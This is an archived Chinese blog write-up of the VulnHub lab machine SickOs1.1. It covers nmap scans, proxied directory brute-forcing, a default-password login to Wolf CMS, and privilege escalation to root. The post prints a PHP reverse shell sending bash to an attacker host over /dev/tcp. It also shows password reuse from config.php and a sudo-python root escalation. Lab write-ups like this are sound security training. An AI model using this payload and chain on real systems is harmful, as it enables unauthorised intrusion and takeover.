---
title: SickOs1.1
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/08/31/sickos1-1
published_at: '2026-08-31'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: SickOs1.1 下载地址： https://download.vulnhub…
license: 版权归原作者所有
content_hash: sha256:594ce3a660c770169fe9777df25f5caed292433e3aaa12aeefaabcb6172436f5
---

> **原文标题**：SickOs1.1
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/08/31/sickos1-1>
> **发布日期**：2026-08-31 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年8月31日2026年8月31日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# SickOs1.1

下载地址：

https://download.vulnhub.com/sickos/sick0s1.1.7z

## 信息扫描

主机发现：

```bash
sudo nmap -sn 10.163.21.0/24

Nmap scan report for 10.163.21.28
Host is up (0.0092s latency).
MAC Address: A2:6E:97:53:CB:92 (Unknown)
Nmap scan report for 10.163.21.218
Host is up (0.00044s latency).
MAC Address: 00:0C:29:16:7B:14 (VMware)
Nmap scan report for 10.163.21.254
Host is up.
Nmap done: 256 IP addresses (3 hosts up) scanned in 3.35 seconds
```

10.163.21.218

TCP端口扫描:

```bash
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-30 16:43 +0800
Nmap scan report for 10.163.21.218
Host is up (0.0040s latency).
Not shown: 65532 filtered tcp ports (no-response)
PORT     STATE  SERVICE
22/tcp   open   ssh
3128/tcp open   squid-http
8080/tcp closed http-proxy
MAC Address: 00:0C:29:16:7B:14 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 20.65 seconds
PS C:\Users\Tian>
```

详细信息扫描：

```bash
sudo nmap -sT -sC -sV -O -p22,3128,8080,9001 10.163.21.218

──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sC -sT -sV -O -p22,3128,8080,9001 192.168.163.135
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-30 06:22 -0400
Nmap scan report for 192.168.163.135
Host is up (0.0014s latency).

PORT     STATE    SERVICE    VERSION
22/tcp   open     ssh        OpenSSH 5.9p1 Debian 5ubuntu1.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   1024 09:3d:29:a0:da:48:14:c1:65:14:1e:6a:6c:37:04:09 (DSA)
|   2048 84:63:e9:a8:8e:99:33:48:db:f6:d5:81:ab:f2:08:ec (RSA)
|_  256 51:f6:eb:09:f6:b3:e6:91:ae:36:37:0c:c8:ee:34:27 (ECDSA)
3128/tcp open     http-proxy Squid http proxy 3.1.19
|_http-server-header: squid/3.1.19
|_http-title: ERROR: The requested URL could not be retrieved
8080/tcp closed   http-proxy
9001/tcp filtered tor-orport
MAC Address: 00:0C:29:16:7B:14 (VMware)
Aggressive OS guesses: Linux 3.2 - 4.14 (95%), Linux 3.8 - 3.16 (95%), Linux 3.10 - 4.11 (92%), Linux 3.13 - 4.4 (92%), Linux 3.13 (91%), Linux 3.13 - 3.16 (91%), OpenWrt Chaos Calmer 15.05 (Linux 3.18) or Designated Driver (Linux 4.1 or 4.4) (91%), Linux 4.10 (91%), Android 5.0 - 6.0.1 (Linux 3.4) (91%), Android 8 - 9 (Linux 3.18 - 4.4) (91%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 37.68 seconds
```

OS信息表明大概率是linux，ssh版本表明靶机是基于debin的Ubutun

[Squid](http://www.squid-cache.org/)是一款非常流行的开源Internet代理和Web缓存应用程序。它可用于降低Web服务器的带宽用量，过滤网络流量，并通过本地缓存常用资源来加速Web访问。此外，Squid还支持各种网络协议，其中包括HTTP、FTP和Gopher协议。同时，Squid不仅支持前向代理，使得内部网络上的客户端可以通过Squid连接到外部网络上的服务器；而且也支持反向代理，使得外部网络上的客户端可以通过Squid连接到内部网络上的服务器，此外还支持拦截或透明代理，以便为客户端和服务器提供透明的连接

3128端口：

![image-20260830184549326](./images/02.webp)

提示url无效：http://192.168.163.135:3128以及https协议访问都报ERROR。

UDP扫描,范扫：

```bash
sudo nmap -sU --top-ports 100 192.163.163.135
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sU --top-ports 100 192.168.163.135
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-30 07:00 -0400
Nmap scan report for 192.168.163.135
Host is up (0.0021s latency).
All 100 scanned ports on 192.168.163.135 are in ignored states.
Not shown: 100 open|filtered udp ports (no-response)
MAC Address: 00:0C:29:16:7B:14 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 4.07 seconds
```

指定端口扫描：

```bash
sudo nmap -sU -p22,8080,3128 192.168.163.135
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sU -p22,8080,3128 192.168.163.135
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-30 07:02 -0400
Nmap scan report for 192.168.163.135
Host is up (0.0011s latency).

PORT     STATE         SERVICE
22/udp   open|filtered ssh
3128/udp open|filtered ndl-aas
8080/udp open|filtered http-alt
MAC Address: 00:0C:29:16:7B:14 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 2.14 seconds
```

没有有效信息。

漏洞脚本扫描：

```bash
sudo nmap --script=vuln -p22,8080,3128 192.168.163.135

┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap --script=vuln -p22,8080,3128 192.168.163.135
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-30 07:04 -0400
Nmap scan report for 192.168.163.135
Host is up (0.0020s latency).

PORT     STATE  SERVICE
22/tcp   open   ssh
3128/tcp open   squid-http
8080/tcp closed http-proxy
MAC Address: 00:0C:29:16:7B:14 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 12.26 seconds
```

没有有效信息。

信息收集已经完成，因为squid是代理服务，尝试代理目录爆破：

```bash
dirb http://192.168.163.135 -p 192.168.163.135:3128

┌──(kali㉿kali)-[~/Desktop]
└─$ dirb http://192.168.163.135 -p 192.168.163.135:3128

-----------------
DIRB v2.22
By The Dark Raver
-----------------

START_TIME: Sun Aug 30 08:36:19 2026
URL_BASE: http://192.168.163.135/
WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt
PROXY: 192.168.163.135:3128

-----------------

GENERATED WORDS: 4612

---- Scanning URL: http://192.168.163.135/ ----
+ http://192.168.163.135/cgi-bin/ (CODE:403|SIZE:291)
+ http://192.168.163.135/connect (CODE:200|SIZE:109)
+ http://192.168.163.135/index (CODE:200|SIZE:21)
+ http://192.168.163.135/index.php (CODE:200|SIZE:21)
+ http://192.168.163.135/robots (CODE:200|SIZE:45)
+ http://192.168.163.135/robots.txt (CODE:200|SIZE:45)
+ http://192.168.163.135/server-status (CODE:403|SIZE:296)

-----------------
END_TIME: Sun Aug 30 08:36:36 2026
DOWNLOADED: 4612 - FOUND: 7
```

既如此，在浏览器设置好代理，查看8080端口的目录：

![image-20260830205823726](./images/03.webp)

8080端口默认页：

![image-20260830205849606](./images/04.webp)

/cgi-bin/：

![image-20260830205931224](./images/05.webp)

/connect：

![image-20260830210027840](./images/06.webp)

可能是提权的文件。

/index.php：

就是默认页

/robots.txt:

![image-20260830210219835](./images/07.webp)

/wolfcms:

![image-20260830210253408](./images/08.webp)

一个cms

*Wolf CMS*是一款内容管理系统（CMS），是在GNUGeneral Public License v3下发布的免费软件。Wolf CMS是由PHP语言编写，是Frog CMS的一个分支。在2010年Packet Publishing开源项目评奖的“Most Promising Open Source Project”分类中杀进了决赛。

没有有效信息，可以直接搜索到该cms的路径组成，找打登录页面

http://192.168.163.135/wolfcms/?/admin/login

![image-20260830211546818](./images/09.webp)

尝试一下弱口密码：

```bash
admin/admin123
admin/admim
.......
```

admin/admin:

![image-20260830214409154](./images/10.webp)

得知是0.8.2：

![image-20260830214828479](./images/11.webp)

![image-20260830214928097](./images/12.webp)

那就自建一个木马,这个cms是基于php的，从index.php看得出来，当然直接看源码也是一样：

```bash
<?php
exec("/bin/bash -c 'bash -i > /dev/tcp/ATTACKING-IP/1234 0>&1'");
```

![image-20260830222239026](./images/13.webp)

![image-20260830222614220](./images/14.webp)

![image-20260830222645804](./images/15.webp)

提升交互性：

```bash
python -c 'import pty;pty.spwan("/bin/bash")'
```

查看权限：

```bash
www-data@SickOs:/home$ pwd
/home
www-data@SickOs:/home$ whoami
www-data
www-data@SickOs:/home$ sudo -l
[sudo] password for www-data:
Sorry, try again.
[sudo] password for www-data:
Sorry, try again.
[sudo] password for www-data:
Sorry, try again.
sudo: 3 incorrect password attempts
www-data@SickOs:/home$
```

不知道密码；

看看自动任务：

```bash
# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the `crontab'
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# m h dom mon dow user  command
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
47 6    * * 7   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
52 6    1 * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
#
```

没有有效信息。

回到初始目录：

```bash
www-data@SickOs:/home$ cd /var/www
www-data@SickOs:/var/www$ ls
connect.py  index.php  robots.txt  wolfcms
www-data@SickOs:/var/www$ ls -la
total 28
drwxrwxrwx  3 root     root     4096 Aug 30 19:59 .
drwxr-xr-x 13 root     root     4096 Dec  6  2015 ..
-rw-------  1 www-data www-data  254 Aug 30 19:59 .bash_history
-rwxrwxrwx  1 root     root      109 Dec  5  2015 connect.py
-rw-r--r--  1 root     root       21 Dec  5  2015 index.php
-rw-r--r--  1 root     root       45 Dec  5  2015 robots.txt
drwxr-xr-x  5 root     root     4096 Dec  5  2015 wolfcms
www-data@SickOs:/var/www$
```

这个.py文件一开始就被我注意到了，出现了!#/usr/bin。：

```bash
www-data@SickOs:/var/www$ cat connect.py
#!/usr/bin/python

print "I Try to connect things very frequently\n"
print "You may want to try my services"
www-data@SickOs:/var/www$
```

而且给的权限很高而且还是root身份运行，可以修改，可以执行：

sduo不知道www-data的密码。

查看config.php:

```bash
ONTRIBUTING.md  README.md  composer.json  config.php  docs  favicon.ico  index.php  public  robots.txt  wolf
www-data@SickOs:/var/www/wolfcms$ cat config.php
<?php

// Database information:
// for SQLite, use sqlite:/tmp/wolf.db (SQLite 3)
// The path can only be absolute path or :memory:
// For more info look at: www.php.net/pdo

// Database settings:
define('DB_DSN', 'mysql:dbname=wolf;host=localhost;port=3306');
define('DB_USER', 'root');
define('DB_PASS', 'john@123');
define('TABLE_PREFIX', '');

// Should Wolf produce PHP error messages for debugging?
define('DEBUG', false);

// Should Wolf check for updates on Wolf itself and the installed plugins?
define('CHECK_UPDATES', true);

// The number of seconds before the check for a new Wolf version times out in case of problems.
define('CHECK_TIMEOUT', 3);

// The full URL of your Wolf CMS install
define('URL_PUBLIC', '/wolfcms/');

// Use httpS for the backend?
// Before enabling this, please make sure you have a working HTTP+SSL installation.
define('USE_HTTPS', false);

// Use HTTP ONLY setting for the Wolf CMS authentication cookie?
// This requests browsers to make the cookie only available through HTTP, so not javascript for example.
// Defaults to false for backwards compatibility.
define('COOKIE_HTTP_ONLY', false);

// The virtual directory name for your Wolf CMS administration section.
define('ADMIN_DIR', 'admin');

// Change this setting to enable mod_rewrite. Set to "true" to remove the "?" in the URL.
// To enable mod_rewrite, you must also change the name of "_.htaccess" in your
// Wolf CMS root directory to ".htaccess"
define('USE_MOD_REWRITE', false);

// Add a suffix to pages (simluating static pages '.html')
define('URL_SUFFIX', '.html');

// Set the timezone of your choice.
// Go here for more information on the available timezones:
// http://php.net/timezones
define('DEFAULT_TIMEZONE', 'Asia/Calcutta');

// Use poormans cron solution instead of real one.
// Only use if cron is truly not available, this works better in terms of timing
// if you have a lot of traffic.
define('USE_POORMANSCRON', false);

// Rough interval in seconds at which poormans cron should trigger.
// No traffic == no poormans cron run.
define('POORMANSCRON_INTERVAL', 3600);

// How long should the browser remember logged in user?
// This relates to Login screen "Remember me for xxx time" checkbox at Backend Login screen
// Default: 1800 (30 minutes)
define ('COOKIE_LIFE', 1800);  // 30 minutes

// Can registered users login to backend using their email address?
// Default: false
define ('ALLOW_LOGIN_WITH_EMAIL', false);

// Should Wolf CMS block login ability on invalid password provided?
// Default: true
define ('DELAY_ON_INVALID_LOGIN', true);

// How long should the login blockade last?
// Default: 30 seconds
define ('DELAY_ONCE_EVERY', 30); // 30 seconds

// First delay starts after Nth failed login attempt
// Default: 3
define ('DELAY_FIRST_AFTER', 3);

// Secure token expiry time (prevents CSRF attacks, etc.)
// If backend user does nothing for this time (eg. click some link)
// his token will expire with appropriate notification
// Default: 900 (15 minutes)
define ('SECURE_TOKEN_EXPIRY', 900);  // 15 minutes
www-data@SickOs:/var/www/wolfcms$
```

得知root/john@123.

登录查看wofl cms的数据库和表单，username和password只是admin/admin

/etc/passwd:

```bash
www-data@SickOs:/var/www/wolfcms$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/bin/sh
bin:x:2:2:bin:/bin:/bin/sh
sys:x:3:3:sys:/dev:/bin/sh
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/bin/sh
man:x:6:12:man:/var/cache/man:/bin/sh
lp:x:7:7:lp:/var/spool/lpd:/bin/sh
mail:x:8:8:mail:/var/mail:/bin/sh
news:x:9:9:news:/var/spool/news:/bin/sh
uucp:x:10:10:uucp:/var/spool/uucp:/bin/sh
proxy:x:13:13:proxy:/bin:/bin/sh
www-data:x:33:33:www-data:/var/www:/bin/sh
backup:x:34:34:backup:/var/backups:/bin/sh
list:x:38:38:Mailing List Manager:/var/list:/bin/sh
irc:x:39:39:ircd:/var/run/ircd:/bin/sh
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/bin/sh
nobody:x:65534:65534:nobody:/nonexistent:/bin/sh
libuuid:x:100:101::/var/lib/libuuid:/bin/sh
syslog:x:101:103::/home/syslog:/bin/false
messagebus:x:102:105::/var/run/dbus:/bin/false
whoopsie:x:103:106::/nonexistent:/bin/false
landscape:x:104:109::/var/lib/landscape:/bin/false
sshd:x:105:65534::/var/run/sshd:/usr/sbin/nologin
sickos:x:1000:1000:sickos,,,:/home/sickos:/bin/bash
mysql:x:106:114:MySQL Server,,,:/nonexistent:/bin/false
www-data@SickOs:/var/www/wolfcms$
```

不妨尝试拿john@123去ssh登录22端口，同时/home目录下有：

```bash
w-data@SickOs:/var/www/wolfcms$ ls /home
sickos
```

尝试登录：

![image-20260831084305253](./images/16.webp)

```bash
ckos@SickOs:~$ whoami
sickos
sickos@SickOs:~$ pwd
/home/sickos
sickos@SickOs:~$ hostname
SickOs
sickos@SickOs:~$
```

那么，回到/var/www/connect.py:

```bash
sickos@SickOs:~$ cd /var/www
sickos@SickOs:/var/www$ ;s
-bash: syntax error near unexpected token `;'
sickos@SickOs:/var/www$ ls
connect.py  index.php  robots.txt  wolfcms
sickos@SickOs:/var/www$ cat connect.py
#!/usr/bin/python

print "I Try to connect things very frequently\n"
print "You may want to try my services"

import os
os.system("/bin/bash")

sickos@SickOs:/var/www$ sudo python connect.py
[sudo] password for sickos:
I Try to connect things very frequently

You may want to try my services
root@SickOs:/var/www# whoami
root
root@SickOs:/var/www#
```

成功提权,查看root:

```bash
ot@SickOs:/root# cat a0216ea4d51874464078c618298b1367.txt
If you are viewing this!!

ROOT!

You have Succesfully completed SickOS1.1.
Thanks for Trying

root@SickOs:/root#
```

## 总结

本靶机考察代理，suqide的快速掌握，wolfcms的快速了解，加入代理的额dirb目录爆破，浏览器代理设置。bash的稳固(python -c ‘import pty;pty.spawn(“/bin/bash”)’，反弹shell的使用。getcap的使用，sudo -l查看权限，/etc/crontab自动任务，/etc/passwd看不看得懂，家目录下存在的用户。考虑密码的通用性。高权限python文件提权的使用。

[SickOs1.1](https://grrchmy.cn/2026/08/31/sickos1-1/)
<https://grrchmy.cn/2026/08/31/sickos1-1/>

作者
:   清屿

发布于
:   2026年8月31日

更新于
:   2026年8月31日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际
